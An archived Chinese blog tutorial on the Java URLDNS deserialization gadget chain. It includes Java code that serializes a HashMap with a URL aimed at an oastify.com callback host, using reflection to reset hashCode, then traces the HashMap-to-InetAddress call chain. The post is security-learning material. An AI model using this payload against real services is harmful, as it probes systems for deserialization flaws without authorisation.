---
title: java反序列化之URLDNS
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/1830i0jy.html
published_at: '2024-04-06'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- 笔记
- java
summary: 整理的笔记
license: 版权归原作者所有
content_hash: sha256:242631288860fc5ad6acbab01392f61d5c599ebd329ceefcbe0a7b2d733018c8
---

> **原文标题**：java反序列化之URLDNS
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/1830i0jy.html>
> **发布日期**：2024-04-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# URLDNS

当我们对一个类进行反序列化操作的时候，会调用该类的readObject方法，

Demo serializeTest.java

```java
package Test;

import java.io.FileNotFoundException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;

public class serializeTest {
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }

    public static void main(String[] args) throws IOException, NoSuchFieldException, IllegalAccessException {
        //Person person = new Person("username",11);
        //System.out.println(person);
        HashMap<URL,Integer> hashMap = new HashMap<>();
        //这里不要发起请求，把url对象的hashcode改成不是-1
        URL url = new URL("http://jm97wyv7516bpv5b21bar09naeg54u.oastify.com");
        Class c = url.getClass();
        Field hashcodefield = c.getDeclaredField("hashCode");
        hashcodefield.setAccessible(true);
        hashcodefield.set(url,123);
        hashMap.put(url,1);
        hashcodefield.set(url,-1);
        serialize(hashMap);
    }
}
```

Demo unserializeTest.java

```java
package Test;

import java.io.FileInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;

public class unserializeTest {
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }

    public static void main(String[] args) throws IOException, ClassNotFoundException {
        //Person person = (Person) unserialize("ser.bin");
        //System.out.println(person);
        unserialize("ser.bin");
    }
}
```

调用链如下

```java
1. HashMap->readObject()
2. HashMap->hash()
3. URL->hashCode()
4. URLStreamHandler->hashCode()
5. URLStreamHandler->getHostAddress()
6. InetAddress->getByName()
```

由于进行了反序列化操作，所以会触发反序列化类的readObject方法，调用了hash方法，继续跟踪

![image-20240330160634829](./images/01.webp)

调用hashcode方法，由于我们传入的是url，所以直接找url类的hashcode方法

![image-20240330160723106](./images/02.webp)

注意判断，如果hashcode等于-1，才会调用this.handler.hashCode

![image-20240330160743661](./images/03.webp)

进入hashcode方法，发现调用了getHostAddress，参数即我们要发送dns请求的地址

![image-20240330160844591](./images/04.webp)

调用getbyName方法，发送dns请求

![image-20240330161058024](./images/05.webp)

在但给map进行赋值的时候，会用到put方法

![image-20240406133851080](./images/06.webp)

![image-20240406133857208](./images/07.webp)

put方法也会调用hash方法，进而将整条链子走了一遍，导致hashcode不为-1

![image-20240406133922526](./images/08.webp)

就导致在这里不会触发hashcode，进而执行失败，所以在序列化前我们需要将hashcode反射赋值回-1，这样才有了我们上边的那条链子
